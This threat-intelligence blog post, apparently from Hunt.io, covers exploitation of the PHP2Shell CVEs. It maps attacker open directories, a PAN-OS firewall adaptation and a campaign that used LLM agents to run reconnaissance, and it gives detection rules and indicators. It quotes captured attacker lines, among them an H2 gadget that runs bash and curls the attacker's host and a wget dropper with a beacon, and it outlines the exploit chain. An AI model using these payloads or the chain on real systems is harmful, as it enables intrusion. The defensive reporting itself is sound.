[68 GB Stolen From a Philippine Government Agency’s Overseas-Employment Databases, Exposed by the Operator’s Own Open Directory](<https://hunt.io/blog/philippine-government-employment-agency-records-stolen>)

[Learn More](<https://hunt.io/blog/philippine-government-employment-agency-records-stolen>)[Hunt.io](<https://hunt.io/>)[Product](<https://hunt.io/products>)[Features](<https://hunt.io/features>)[OEM](<https://hunt.io/oem>)[Pricing](<https://hunt.io/pricing>)[About](<https://hunt.io/about>)[Blog](<https://hunt.io/blog>)[Login](<https://portal.hunt.io/sign-in>)[Get a Demo](<https://hunt.io/get-started>)To embed a website or widget, add it to the properties panel.[68 GB Stolen From a Philippine Government Agency’s Overseas-Employment Databases, Exposed by the Operator’s Own Open Directory](<https://hunt.io/blog/philippine-government-employment-agency-records-stolen>)

[Learn More](<https://hunt.io/blog/philippine-government-employment-agency-records-stolen>)[Hunt.io](<https://hunt.io/>)[Product](<https://hunt.io/products>)[Features](<https://hunt.io/features>)[OEM](<https://hunt.io/oem>)[Pricing](<https://hunt.io/pricing>)[About](<https://hunt.io/about>)[Blog](<https://hunt.io/blog>)[Login](<https://portal.hunt.io/sign-in>)[Get a Demo](<https://hunt.io/get-started>)To embed a website or widget, add it to the properties panel.[68 GB Stolen From a Philippine Government Agency’s Overseas-Employment Databases, Exposed by the Operator’s Own Open Directory](<https://hunt.io/blog/philippine-government-employment-agency-records-stolen>)

[Learn More](<https://hunt.io/blog/philippine-government-employment-agency-records-stolen>)[Hunt.io](<https://hunt.io/>)To embed a website or widget, add it to the properties panel.[Home](<https://hunt.io/>)

[Blog](<https://hunt.io/blog>)

PHP2Shell One Week Later: Honeypot Shells on the Web, a Path to Root on Palo Alto Firewalls

# PHP2Shell One Week Later: Honeypot Shells on the Web, a Path to Root on Palo Alto Firewalls

Published on

Oct 30, 2026

PHP2Shell emerged from two critical PHP memory-safety vulnerabilities, [CVE-2026-109618](<https://portal.hunt.io/vulnerability/cve/CVE-2026-109618>) and [CVE-2026-109619](<https://portal.hunt.io/vulnerability/cve/CVE-2026-109619>), rated CVSS 4.0 9.2 and patched on October 21, 2026. The flaws affect how PHP handles session uploads and out-of-memory conditions, creating a path to remote code execution under vulnerable configurations.

We already covered the exposure side on 2026-10-22, [mapping roughly 3.19 million internet-facing PHP hosts and the first open directories](<https://hunt.io/blog/php2shell-cve-2026-109618-109619-open-directories>) staging php2shell tooling. This report goes the other way. We take the public exploitation reports from watchTowr, 0x4D31, GreyNoise, Wiz, and CrowdStrike and pivot back into our [AttackCapture™](<https://hunt.io/features/attackcapture>) open-directory data to see who is running this, how operators are adapting it, and how far it has really gone. We separate confirmed php2shell compromise from tooling, attempted attacks, and compromises that turned out to use a different bug.

Our continued AttackCapture™ investigation identified additional exploit infrastructure, including a host at 130.94.67\[.\]235 (IP previously undisclosed) serving a proof of concept that repackages the PHP exploit chain for PAN-OS. Separately, [Dream Research](<https://dreamgroup.com/blog/chained-php2shell-exploit-roots-25-servers>) reported a campaign in which attackers chained PHP2Shell with the Fragnesia Linux kernel privilege-escalation vulnerability (CVE-2026-46300) to obtain root access on 25 servers. Unit 42 subsequently reported that it [verified](<https://unit42.paloaltonetworks.com/cve-2026-109618-cve-2026-109619/>) the same attacker's tooling and the reported results.

## Key findings

- Our open-directory hunt uncovered 616 PHP2Shell-related files, revealing a broad ecosystem of exploit development and staging infrastructure.
- We found shared exploit kits, cloned PoCs, custom heap exploits, scanners, and post-exploitation tooling across multiple hosts.
- A shared ASLR-bypass kit was byte-identical across four hosts, with lab logs confirming execution as www-data.
- Shells have been confirmed only on honeypots and sensors by watchTowr, 0x4D31, and GreyNoise. Wiz and CrowdStrike found none. On the open internet, there is still no evidence of reliable mass compromise, but php2shell has been used to root internet-facing PAN-OS firewalls, the first confirmed production compromises.
- In one capture, an operator ran php2shell against a national government, got only a crash, and then broke in with a different bug.
- A PAN-OS-focused repackaging was exposed at 130.94.67\[.\]235. Files including panos_rce_poc.py and prce.py show adaptation of the PHP2Shell technique for a firewall-management environment.
- Operators stage these kits against hand-picked, high-value targets: a government finance ministry, a national bank, a government e-invoicing platform, telecom, and university systems.
- One operator wrote its own heap exploit and ships a log cleaner, which is more effort than running a public PoC.

## PHP2Shell: The Vulnerability and Exploitation Chain

[PHP's own advisories](<https://www.php.net/archive/2026.php#2026-10-21-5>) describe CVE-2026-109618 and CVE-2026-109619 as two related memory-safety bugs in PHP core. Both are rated CVSS v4.0 9.2 and fixed in PHP 8.2.35, 8.3.36, 8.4.27, and 8.5.12.

1. CVE-2026-109618 (GHSA-w8hw-w9fx-j79w) is a use-after-free reachable when PHP's old out-of-memory path calls longjmp() to abort a request without accounting for memory that was only partially set up, so the later request-cleanup step reads or branches on invalid state.
2. CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp) is a related use-after-free where global state that should point into request memory is not reset correctly and can be read across requests after that memory is freed.

A third tracking entry, [CVE-2026-115560](<https://www.php.net/archive/2026.php#2026-10-23-1>), was opened on October 23 after the leak with no technical detail of its own. Its only [public guidance, from cPanel](<https://support.cpanel.net/hc/en-us/articles/44488655369367-PHP-Security-Release-CVE-2026-115560>), is to disable session.upload_progress as a stopgap, which is the same mitigation the original advisories point to.

session.upload_progress, on by default in PHP since version 5.4, is the practical way in. During a multipart upload, it writes progress data, including an attacker-controlled key, into the session file before the request finishes initializing, which is why it sits at the center of nearly every proof of concept we pulled from open directories.

The [full chain one operator's own tooling documents](<https://qideng.substack.com/p/php2shell-dissecting-phps-critical>) in detail uses that entry point to corrupt the Zend memory allocator, leak the libphp base address to defeat ASLR, then forge a destructor pointer so a later free calls system(). A [publicly staged README spells out the three stages almost exactly as PHP's advisory](<https://github.com/ikow/php2shell-poc/blob/main/README.md>) describes the underlying bug class:

1. Heap groom. An out-of-bounds read leaks the Zend memory-manager chunk base.
2. libphp leak. A forged zend_string length exposes the destructor pointer and the libphp base, defeating ASLR.
3. Remote code execution, by forcing a call through the forged pointer.

If the target already has a local file inclusion bug, an operator can skip the heap work entirely, write PHP code into the session file through session.upload_progress, then include that file through the existing LFI. One tool we pulled calls this step chain_a_session_lfi.py, and its documentation is explicit that it needs nothing disabled on a stock install, only an existing include bug to reach the planted code.

Reliability remains the key limitation, as triggering a use-after-free does not guarantee control over subsequent memory access. The address-leak stage also depends heavily on PHP's build, memory limits, and worker model, with frequent memory exhaustion distinguishing attempted exploitation from reliably demonstrated success.

## PHP2Shell Exploitation in the Wild: What the Evidence Shows

Public reporting doesn't fully agree, and the split that matters is simple: who observed exploitation, and who looked and saw none.

- [0x4D31](<https://github.com/0x4D31/honeypot-data/blob/main/reports/php2shell/2026-10-24-confirmed-rce.md>) (Adel Karimi) ran PHP 8.4.26 honeypots and logged 32 shells from [162.35.99\[.\]94](<https://portal.hunt.io/ip/162.35.99.94>) across three targets, plus 3 from [15.204.59\[.\]70](<https://portal.hunt.io/ip/15.204.59.70>), on 2026-10-24. The signal he trusted was an Apache worker spawning a shell, not an HTTP 200. He also flagged his test as a single-worker setup, which is kind to the exploit.
- [GreyNoise](<https://php.events.greynoise.io/>) logged 5 shells from [2.59.133\[.\]151](<https://portal.hunt.io/ip/2.59.133.151>) on 2026-10-28 and 10-29, again apache2 spawning sh. The spawned shell ran a curl to an integer-encoded version of the attacker's own IP, then sleep 5.
- [Wiz](<https://www.wiz.io/blog/php2shell-exploitation-so-far>) published on 2026-10-27 and took the other side. Its attempts mostly triggered memory exhaustion and failed the address leak, and it saw no end-to-end success in its own telemetry. It credited the honeypot result but called it a favorable configuration.
- [CrowdStrike](<https://www.crowdstrike.com/en-us/blog/obstacles-to-weaponizing-php2shell-likely-constrain-exploitation/>) reached the same conclusion on 2026-10-23: no exploitation in the wild or in its own honeypots, only testing and failed attempts, and no public exploit it judged good enough for widespread use.

So three independent honeypot networks confirm the bug works in some conditions, while two major vendors looked and saw nothing land. watchTowr[reported](<https://watchtowr.com/intelligence/php-remote-code-execution-php2shell/>) exploitation of both CVEs on its Attacker Eye honeypots on 2026-10-21, the earliest of the three, alongside the shells 0x4D31 and GreyNoise logged. None of these honeypot results show it reliably compromising arbitrary production servers, and every vantage point in this section is a honeypot or a sensor. The confirmed production compromises are against PAN-OS, covered below.

Several other firms, including Tenable, Sophos, Zscaler, Elastic, and Tanium, published advisories and detection guidance but reported no exploitation of their own. This is the public reporting available as of October 30, not necessarily a complete record.

The earliest careful assessment said the same thing. On 2026-10-21, the day the fixes landed and before the week of alarm, Daniel Card at PwnDefend [weighed how likely mass exploitation really was](<https://www.pwndefend.com/2026/10/21/how-likely-is-mass-exploitation-of-php2shell/>) and called it a high-alert but not-yet-active scenario: mass denial of service and memory disclosure were the probable outcomes, while reliable RCE would stay tied to specific stacks (SAPI, memory_limit, architecture). That held for the open internet. It did not hold for uniform appliance stacks. php2shell has since been used to root internet-facing PAN-OS firewalls, the stack-specific reliable RCE Card identified as the real risk.

The three IPs behind those confirmed shells are below.

### Confirmed shells on honeypots and sensors

IPHost / ASNCountryReported byNotes[162.35.99\[.\]94](<https://portal.hunt.io/ip/162.35.99.94>)InterServer (AS19318)US0x4D31, Wiz32 shells; also stages a separate Metabase/H2 RCE on :8090[15.204.59\[.\]70](<https://portal.hunt.io/ip/15.204.59.70>)OVHUS0x4D31, Wiz3 shells; opendir on :81 with an sh dropper and integer-IP beacon[2.59.133\[.\]151](<https://portal.hunt.io/ip/2.59.133.151>)dataforest GmbH (AS58212)DEGreyNoise5 shells; boundaries ----lf and ----rceStock, which we do not see in our dataTo pull these up, search each IP in [AttackCapture™](<https://hunt.io/features/attackcapture>), or run the open-directory query from our Query Playbook:

```
SELECT
  file_url,
  file_name
 FROM
  open_directories
 WHERE
  ip  = '162.35.99.94' OR  ip  = '15.204.59.70' OR  ip  = '2.59.133.151' GROUP BY
  file_url,
  file_name
  Copy
```

Output example:

Figure 1. A HuntSQL query to find filenames exposed through open directories across three IP addresses, 162.35.99\[.\]94, 15.204.59\[.\]70, and 2.59.133\[.\]151.The [query](<https://portal.hunt.io/sql?sql=SELECT%0A++file_url%2C%0A++file_name%0AFROM%0A++open_directories%0AWHERE%0A++ip+%3D+%27162.35.99.94%27%0A++OR+ip+%3D+%2715.204.59.70%27%0A++OR+ip+%3D+%272.59.133.151%27%0AGROUP+BY%0A++file_url%2C%0A++file_name&run=true&page=0&size=25&sizeWasCapped=false&hl=true&ec=true&tf=30&hasExplicitTimeframe=false&tab=results>) returned 107 events since September 29, 2026, indicating repeated activity involving five distinct file URLs across the observed timeframe. The files include a SQL proof of concept, HTTP logs, and several numbered or versioned resources.

On [162.35.99\[.\]94](<https://portal.hunt.io/ip/162.35.99.94>), the open directory on :8090 is not php2shell at all. It is an H2 database RCE gadget aimed at Metabase, a different tool the same host happens to run:

```
CREATE  ALIAS IF  NOT EXISTS EXEC AS 'void run(String cmd) throws java.io.IOException { Runtime.getRuntime().exec(new String[]{"bash","-c",cmd}); }' ;
 CALL EXEC ( 'curl -s -m 5 http://162.35.99[.]94:8090/metabase-rce-139.162.86[.]33' );
  Copy
```

Figure 2. The open directory on 162.35.99\[.\]94:8090, one of the three confirmed php2shell shell sources. The exposed files show an H2/Metabase RCE gadget (poc.sql) and an HTTP log showing days of scanning traffic from other actors hitting the same box.On [15.204.59\[.\]70](<https://portal.hunt.io/ip/15.204.59.70>), the open directory holds the second-stage dropper and a beacon that calls home to an integer-encoded form of its own IP:

```
# identify, beacon, second-stage pull over wget/curl, self-contained
wget -q -O /tmp/.s2  "http://15.204.59[.]70:81/s2" # beacon back, integer-IP http, no SNI
wget -q -O /dev/null  "http://265042758:81/b?..."  Copy
```

Figure 3. Post-exploitation staging on 15.204.59\[.\]70:81. s2_new fingerprints the host, pulls the s2 payload, and beacons back to an integer-encoded form of its own IP with no SNI, one of the confirmed php2shell shell sources, caught in the act of staging its next stage.## Mapping the PHP2Shell Exploit Infrastructure

The public reports show where shells landed. They do not show the tooling behind them, and that is what our open-directory data maps next. The hunting methodology began with three confirmed IPs and publicly reported file artifacts as initial indicators. AttackCapture™ Code Search was used to search indexed open-directory file contents for key strings, including session.upload_progress and the relevant CVE identifiers, identifying [616 matching files](<https://portal.hunt.io/attackcapture/code-search?q=%22%5C%22session.upload_progress%5C%22%22&run=true>) as of October 30.

Figure 4. AttackCapture™ Code Search showing 616 matches for the 'session.upload_progress' string searchHuntSQL's open_directories table was used to validate timestamps and host activity, while IP enrichment provided ASN, hosting provider, and country details for infrastructure attribution.

Note: An exposed toolkit on an open directory proves the tooling is present, not that any given target was hit.

Host:portRoleKey filesNew here[208.115.245\[.\]98](<https://portal.hunt.io/attackcapture/filemanager?host=http://208.115.245.98:8088>) / .99 / .102 :8088Toolkit staging cluster, cloned PoCs plus a running copyphp2shell_dl/ (ikow, mnk-works, murrez, zr0n), p2s_run/poc.py 535b9e29Yes[185.242.106\[.\]140:8000](<https://portal.hunt.io/attackcapture/filemanager?host=http://185.242.106.140:8000>)Operational toolkitvcript.py, sc.py heap RCE, scanners, vcsu7 log cleanerYes[45.39.190\[.\]176:8000](<https://portal.hunt.io/attackcapture/filemanager?host=http://45.39.190.176:8000>)Dev/build box plus a Moodle workspacechain_a_session_lfi.py (= vcript.py), compiled PHP 8.4.15Yes130.94.67\[.\]235 ([:80](<https://portal.hunt.io/attackcapture/filemanager?host=http://130.94.67.235>), [:8080](<https://portal.hunt.io/attackcapture/filemanager?host=http://130.94.67.235:8080>))Same bug repackaged for PAN-OSpanos_rce_poc.py / prce.py 1c93ea48Yes[45.83.180\[.\]113:19001](<https://portal.hunt.io/attackcapture/filemanager?host=http://45.83.180.113:19001>)php2shell IoC/kit trackerphp2shell_watch_report.txtYes[15.204.59\[.\]70:81](<https://portal.hunt.io/attackcapture/filemanager?host=http://15.204.59.70:81>)Post-exploitation stagings2 dropper, s2_new integer-IP beaconContents new85.121.179\[.\]129 ([:53](<https://portal.hunt.io/attackcapture/filemanager?host=http://85.121.179.129:53>), [:80](<https://portal.hunt.io/attackcapture/filemanager?host=http://85.121.179.129:80>), [:443](<https://portal.hunt.io/attackcapture/filemanager?host=http://85.121.179.129:443>))Exploit-development hostphp2shell-bypass-aslr-exp tree; cmd*.log info-leakYes[34.146.20\[.\]31](<https://portal.hunt.io/attackcapture/filemanager?host=http://34.146.20.31:8181>) / [38.60.136\[.\]217](<https://portal.hunt.io/attackcapture/filemanager?host=http://38.60.136.217:8111>) / [96.126.130\[.\]81](<https://portal.hunt.io/attackcapture/filemanager?host=http://96.126.130.81:9999>) / [101.133.233\[.\]159](<https://portal.hunt.io/attackcapture/filemanager?host=http://101.133.233.159:8080>)Shared 9bie kit, lab RCE to www-dataphp2shell-bypass-aslr-exp (byte-identical), poc_109618.pyYes[130.12.180\[.\]89:8000](<https://portal.hunt.io/attackcapture/filemanager?host=http://130.12.180.89:8000>)php2shell attempted, failed; pivoted to a web-framework RCEp2s_run.py, php2shell_*.log (RCE unreachable)Yes[198.41.83\[.\]165:8000](<https://portal.hunt.io/attackcapture/filemanager?host=http://198.41.83.165:8000>)/ [198.41.83\[.\]174:8000](<https://portal.hunt.io/attackcapture/filemanager?host=http://198.41.83.174:8000>)Shared operator, php2shell plus password-cracking and scanningp2s_exp.py, identical SHA-256 8e655357b2... on both hosts, alongside hydra and nucleiYes[18.136.195\[.\]202:8888](<https://portal.hunt.io/attackcapture/filemanager?host=http://18.136.195.202:8888>)Public PoC with a bundled ModSecurity detection rulecve-2026-109618-php2shell/README.md, modsecurity-php2shell.confYes[95.41.54\[.\]130:80](<https://portal.hunt.io/attackcapture/filemanager?host=http://95.41.54.130:80>)Operator workstation running an AI offensive framework that tests php2shell among other bugsARTEX-main/ transcripts, alongside evilginx2 and cloud-attack tooling unrelated to php2shellYesTo sum up, we have mapped some of the open directories in multiple categories.

Figure 5. The php2shell staging servers we captured, grouped by operator. The same 9bie ASLR-bypass kit is byte-identical across four of them, lab-proven to reach www-data. This shared kit has not been observed landing on a live victim; the confirmed PAN-OS compromises trace to a separate operator.The kits behind these files group into a few distinct operators.

### Inside the Operators' Exploit Toolkits

Our analysis found multiple groups running the same bug through different kits. One pattern, a single kit shared across many more operators, is covered separately below.

We have found a cluster of three open directories hosted at [208.115.245\[.\]98](<https://portal.hunt.io/ip/208.115.245.98>), [208.115.245\[.\]99](<https://portal.hunt.io/ip/208.115.245.99>), and [208.115.245\[.\]102](<https://portal.hunt.io/ip/208.115.245.102>), on port 8088 with the same layout. Each serves a php2shell_dl/ folder of cloned public repos and a live copy under p2s_run/. The running poc.py is identical on all three, which is what ties them together.

One cloned README states the target plainly: an automated php2shell exploit for CVE-2026-109618 and CVE-2026-109619, unauthenticated RCE in the PHP engine through session.upload_progress heap corruption.

Figure 6. README for the 'php2shell' exploit (CVE-2026-109618/109619) that contains vulnerability explanation, exploitation chain, usage examples, offset-resolution methods, mitigation guidance, and references to related GitHub projects and research.The second example pairs two open directories hosted at [185.242.106\[.\]140](<https://portal.hunt.io/attackcapture/filemanager?host=http://185.242.106.140:8000>) and [45.39.190\[.\]176](<https://portal.hunt.io/attackcapture/filemanager?host=http://45.39.190.176:8000>). Our analysis found two exploits with a byte-identical core: vcript.py on one and chain_a_session_lfi.py on the other, and both import the same helper whose docstring reads, "Shared utilities for php2shell exploits."

Figure 7. Proof-of-concept exploit for CVE-2026-109618/109619; crafts multipart requests, injects PHP into session upload progress, and triggers LFI for pre-auth RCE.This operator runs two techniques in parallel: the session-injection LFI chain and a hand-written heap exploit with hardcoded offsets for a specific PHP 8.4.26 Apache build. It also ships a utmp and wtmp log cleaner, which tells us it expects interactive shells on hosts it actually hits. Output comes back in the HTTP response directly, so there is no separate command-and-control channel to find.

### The exception that landed: Palo Alto PAN-OS firewalls rooted

This is the most important finding in this report, and it is not one more operator in the list above. On the open internet php2shell mostly dies in memory exhaustion. Palo Alto PAN-OS management is the exception, because it runs one uniform PHP 8.0.30 build across every unpatched box, which turns the unreliable heap chain into a calibratable, repeatable exploit.

We identified an exposed open directory at [130.94.67\[.\]235](<https://portal.hunt.io/attackcapture/filemanager?host=http://130.94.67.235:8080>) hosting a PAN-OS-focused adaptation of the PHP2Shell exploit chain. The directory contains two relevant files, panos_rce_poc.py and prce.py, indicating that the operator had adapted the PHP memory-corruption vulnerability for a different attack surface: Palo Alto Networks PAN-OS firewall management interfaces.

Figure 8. Exposed open directory at 130.94.67\[.\]235 hosting a PAN-OS-focused adaptation of the PHP2Shell exploit chainThis is the first confirmed real-world php2shell compromise we can point to, and subsequent research by Dream Research [documented](<https://dreamgroup.com/blog/chained-php2shell-exploit-roots-25-servers>) an active exploitation campaign using a custom PHP2Shell implementation specifically developed and tailored for PAN-OS.

In its investigation, published on October 26 and updated October 29, Dream Research detailed how an attacker combined CVE-2026-109618 and CVE-2026-109619 (PHP2Shell) with [CVE-2026-46300 (Fragnesia)](<https://nvd.nist.gov/vuln/detail/cve-2026-46300>), a Linux kernel privilege-escalation vulnerability. The first exploit provided unauthenticated remote code execution through PHP's session.upload_progress mechanism on the PAN-OS management web server (appweb).

Figure 9. Proof-of-concept exploit targeting PAN-OS PHP session.upload_progress vulnerability. Crafts large multipart/form-data requests to leak addresses and forge structures to invoke system() for unauthenticated RCE.The attacker then used Fragnesia to escalate privileges from the web-server execution context to root. The PHP2Shell implementation was a custom, non-public exploit rather than a copy of an existing public proof of concept. It was specifically adapted to PAN-OS and used version-dependent memory offsets and carefully calibrated heap layouts.

The attacker identified approximately 19,000 internet-facing PAN-OS firewalls, fingerprinted around 5,000 responsive devices, and narrowed the list to 240 targets matching the required geographic and software-version profiles. The automated exploitation campaign successfully rooted 24 firewalls initially. The attacker subsequently prioritized systems associated with a US government-affiliated environment, establishing a persistent reverse SSH tunnel into its internal network and exploiting an additional internal firewall management server. This brought the total to 25 compromised servers.

The operator did not run this by hand. The same directory held aiscan, an autonomous reconnaissance and scanning framework wired to two large language models, DeepSeek as its primary driver and Kimi for vision tasks such as reading captured screenshots, with target discovery handled by the FOFA search engine rather than a model. Claude Code was also present on the host.

Figure 10. AttackCapture™ showing the operator’s aiscan.yaml, API key redacted. The provider fields (openai, anthropic) and the “Kimi (Anthropic)” note are API-compatibility labels, not the vendors; the base_url and model lines name the real services, DeepSeek and Kimi.The operator's own instructions to the agent, recovered from its session logs, are written in Chinese. What the AI layer does here is orchestrate the campaign: it drives discovery, triage, and the scan-and-verify loop behind the target selection that pared roughly 19,000 firewalls down to a few hundred worth attacking.

The exploit itself, the php2shell and Fragnesia chain with its per-build memory offsets, is hand-calibrated work, and nothing in the capture shows a model writing it. The shift worth noting is not that AI built the exploit, but that it ran the operation around it, turning a hand-made chain into an automated, repeatable campaign.

Given its significance, we are covering this PAN-OS campaign in a dedicated analysis of its own.

### More operators and public PoCs

Another pair hosted at [198.41.83\[.\]165](<https://portal.hunt.io/attackcapture/filemanager?host=http://198.41.83.165:8000>) and [198.41.83\[.\]174](<https://portal.hunt.io/attackcapture/filemanager?host=http://198.41.83.174:8000>) on port 8000, hosted on the same network (VINAKOM COMMUNICATIONS, AS36327, US), runs an identical php2shell exploit script (p2s_exp.py) alongside Hydra for password attacks and Nuclei for broader scanning.

One of the two hosts also exposed a leaked Google Gemini API key in plaintext, picked up by our automated secret scanning. The exploit script itself is a careful, documented implementation of the session-poisoning-plus-LFI chain, built to work against a stock PHP install with session.upload_progress on, cleanup on, and no server-side setting disabled, as long as an existing local file inclusion is available to trigger the include.

Figure 11. Python exploit for CVE-2026-109618 / CVE-2026-109619. Crafts multipart POSTs to poison PHP session files via upload_progress and triggers inclusion via LFI to achieve RCE. Uses raw sockets, threading, timing/drip technique, and configurable session paths/prefix/suffix.A separate host, [18.136.195\[.\]202](<https://portal.hunt.io/attackcapture/filemanager?host=http://18.136.195.202:8888>) on port 8888, hosted on AWS in Singapore, stages a cloned proof of concept whose README documents the same three-stage heap leak, libphp leak, and forged-destructor chain described above, matched almost word for word against the official GHSA advisory text for both CVEs.

Figure 12. Multiple README files documenting security research and proof-of-concept exploits, including PHP2Shell, Node2Shell, and container-escape vulnerabilities.Note: On names: the handles in the code, ikow, LordX, and Tr0y, are the authors of the public PoCs and the reused log cleaner. They are not the operators. Treat them as tool lineage, not attribution.

### An exploit still in development, with the hard part working

One more capture deserves separating from the operator clusters above. [85.121.179\[.\]129](<https://portal.hunt.io/ip/85.121.179.129>) (AS48753, AlexHost SRL, Chisinau, Moldova) is not a staging box running someone else's kit. It is an exploit-development tree, 4,768 files and about 620 MB, served open across ports 53, 80, and 443 and updated as recently as 2026-10-28 03:37 UTC. We first captured it on 2026-10-26.

After the analysis, we found the working notes of someone building the heap exploit, such as chunk-sweep and heap-grooming scripts, out-of-bounds probes, and dozens of timestamped run logs. Several of the research notes inside, written mostly in Chinese, work through PHP's own RINIT initialization order in detail, tracing exactly where in the request lifecycle the session.upload_progress callback runs relative to PHP's normal startup, and using that timing to explain why some chains succeed and others only crash the worker.

One proof-of-concept script on the host, sup_poc.py, documents a pure cross-request trigger for the bug with no application-level session code required at all, sending one request that forces an out-of-memory bailout after session initialization, then a second request that reads back the resulting state.

Figure 13. Proof-of-concept exploit for CVE-2026-109618. Crafts multipart POSTs (Request A with file + huge field, Request B without file) to trigger php_session_rfc1867 cleanup and dereference stale session vars; used to reproduce triggerable memory bug/OOM conditions.In the operator's own cmd5.log, that step is working:

```
leak 819208 ptrs 8762
B2 1 1.4s vl=384 n1=2000 n2=1990 name_len=10 rc=1 ptr=0x7fffa42f8000 ht=384 resp=229781 status= 'HTTP/1.1 200 OK'  Copy
```

The ten-character name_len is the same multipart-boundary tell we flag under detection. The HTTP 200 carries leaked heap pointers back to the operator, and the log resolves a base address from them. This is the first time in our own data we have caught the address-leak primitive succeeding against a real target instead of dying in memory exhaustion.

Note: The logs we reviewed reach a working leak, not confirmed command execution on a live production host, and the target it is aimed at is not one we can confirm from the capture.

### The same kit, many operators, deliberate targets

The Moldova workbench is not a one-off. The same ASLR-bypass tree, byte-identical by SHA-256, turns up across four more open directories captured between October 22 and October 27, [34.146.20\[.\]31](<https://portal.hunt.io/attackcapture/filemanager?host=http://34.146.20.31:8181>), [38.60.136\[.\]217](<https://portal.hunt.io/attackcapture/filemanager?host=http://38.60.136.217:8111>), [96.126.130\[.\]81](<https://portal.hunt.io/attackcapture/filemanager?host=http://96.126.130.81:9999>), and [101.133.233\[.\]159](<https://portal.hunt.io/attackcapture/filemanager?host=http://101.133.233.159:8080>). The exploit scripts, the leak tool (tools/aslr_run.py), the lab configurations, and even the debugger logs match from host to host. This is one kit shared between operators, not several people independently building the same thing.

Figure 14. Contacts local HTTP endpoints to parse heap/libc leaks, crafts parameters for dynamic exploit, checks /tmp/x for proof output.On those four hosts, the kit works in a lab. The operators' own logs record a shell running as the web server user against vulnerable PHP builds, 8.2.34 and 8.4.26, with the address-leak step solved, the same result read on the Moldova host. One log line states the proof outright: uid=33(www-data)gid=33(www-data)groups=33(www-data). The capability is real, and it is spreading between operators who are not in the same group.

```
tools/aslr_run.py  sha256 5e99d6023dce...  identical on 34.146.20[.]31 - 38.60.136[.]217 - 101.133.233[.]159
from the kit 's own notes:  PROOF: uid=33(www-data) gid=33(www-data) groups=33(www-data)
  Copy
```

The staging directories hold hand-picked targets: a government finance ministry in Central Africa, a national bank in a European microstate, a government e-invoicing platform in East Asia, a commercial and telecom group in Southeast Asia, and university and procurement systems in the Caucasus.

Figure 15. Where the operators aimed php2shell, by sector and region. These staged targets were not confirmed compromised by php2shell. Separately, php2shell was used to root internet-facing PAN-OS firewalls.One capture shows what happens when the kit meets a target like that. On [130.12.180\[.\]89](<https://portal.hunt.io/attackcapture/filemanager?host=http://130.12.180.89:8000>), an operator ran the full php2shell chain (p2s_run.py) against a national government in Eastern Europe, and it failed. The logs confirm that RCE was unsuccessful in the target configuration, with attempts resulting only in crashes and memory exhaustion. Session files remained outside the webroot, preventing execution.

Figure 16. Exploit script targeting php2shell CVE. Crafts large multipart requests to trigger OOM, uploads a PHP payload into a session filename, then probes possible sess_* paths to execute commands.The operator ultimately gained access by exploiting a separate server-side vulnerability, confirming that PHP2Shell was attempted against a government target but did not succeed.

```
the operator 's own run log, target redacted:
count=1500  →  http-5xx
progress-upload: ok
[shell] не подтверждён   (sess_* вне webroot / не исполняется)
[СВОДКА] target=https://<gov>/  OOM=ДА   shell=НЕТ
  Copy
```

One of the operators we captured left an AI assistant's session log in an open directory. The transcript, in Chinese, works through the php2shell advisory and the public exploit, and ties into an AI-driven offensive workflow we have covered before. A small but concrete marker of where this is heading: the exploit research itself handed to an agent. Set the open directories beside the public reporting and the PAN-OS campaign, and the assessment follows.

## Assessment: PHP2Shell Has Moved Beyond Proofs of Concept

PHP2Shell's exploitation picture has changed materially. Our initial investigation documented a growing ecosystem of proof-of-concept exploits, shared toolkits, exploit-development environments, and operators attempting to turn PHP memory-corruption vulnerabilities into reliable remote code execution. At that stage, successful compromise of production systems remained difficult to establish from our own observations.

Subsequent reporting has raised the level of concern. Dream Research documented a campaign in which attackers chained PHP2Shell with the Fragnesia kernel privilege-escalation vulnerability to obtain root access on 25 servers. Unit 42 later reported independently verifying the same attacker's tooling and the reported results. These findings establish that the threat extends beyond experimental tooling and isolated honeypot observations.

For defenders, the priority is no longer simply to anticipate whether PHP2Shell might be weaponized. Successful exploitation has been reported, and chaining PHP2Shell with a privilege-escalation vulnerability demonstrates how an initial foothold can become a deeper infrastructure compromise. The recommendations that follow address both the PHP exploit and the escalation path behind it.

Recommendations

- Patch to PHP 8.2.35, 8.3.36, 8.4.27, or 8.5.12 depending on branch, closing CVE-2026-109618 and CVE-2026-109619 outright.
- Where patching has to wait, set session.upload_progress.enabled = 0 in php.ini, the same stopgap cPanel shipped for CVE-2026-115560.
- Add a WAF or reverse proxy rule flagging multipart POST requests with no User-Agent, a boundary under roughly twelve characters, and an oversized PHPSESSID cookie.
- Add a host rule, auditd or EDR, alerting whenever an apache2 or php-fpm worker process spawns /bin/sh.
- Add an egress rule flagging Apache or php-fpm making outbound connections to a raw IP address with no SNI.
- Add a SIEM correlation rule for more than three multipart POSTs to the same PHP endpoint from one source within 60 seconds.
- Run a YARA rule for the kit's own markers, attacksessionid0001, __PHP2SHELL_PROBE, and php2shell-scan, across web server temp and upload directories.

## Indicators of Compromise

The indicators below are defanged. They cover the confirmed-shell sources, the staging and exploit-development hosts, and the file hashes behind the shared kit. The queries to reproduce them are in the detection section above.

IP / hostASNHosting providerCountryRole162.35.99\[.\]94AS19318InterserverUSConfirmed source, honeypot shells15.204.59\[.\]70AS16276OVHUSConfirmed source, honeypot shells2.59.133\[.\]151AS58212dataforest GmbHDEConfirmed source, GreyNoise208.115.245\[.\]98:8088AS46475Limestone NetworksUSStaging cluster208.115.245\[.\]99:8088AS46475Limestone NetworksUSStaging cluster208.115.245\[.\]102:8088AS46475Limestone NetworksUSStaging cluster185.242.106\[.\]140:8000AS42532SIA VEESPLVOperational toolkit45.39.190\[.\]176:8000AS211273Cloud Software FZCOHKDev/build box, Moodle victim130.94.67\[.\]235:80,8080AS154177Light Node LimitedJPPAN-OS repackage45.83.180\[.\]113:19001AS62005BlueVPSEEIoC/kit tracker15.204.59\[.\]70:81AS16276OVHUSPost-exploitation staging162.35.99\[.\]94:8090AS19318InterserverUSMetabase/H2, separate exploit85.121.179\[.\]129AS48753AlexHost SRLMDExploit-development host; lab info-leak working34.146.20\[.\]31AS396982Google LLCJPShared 9bie kit, lab RCE38.60.136\[.\]217AS154177Light Node LimitedFRShared 9bie kit, lab RCE96.126.130\[.\]81AS149440EvoxtJPShared 9bie kit (variant), lab RCE101.133.233\[.\]159AS37963Alibaba CloudCNShared 9bie kit plus scanner144.217.161\[.\]236AS16276OVHCAStaging; govt finance targets152.42.245\[.\]8AS14061DigitalOceanSGStaging; commercial targets23.27.25\[.\]75AS149440EvoxtDEStaging; 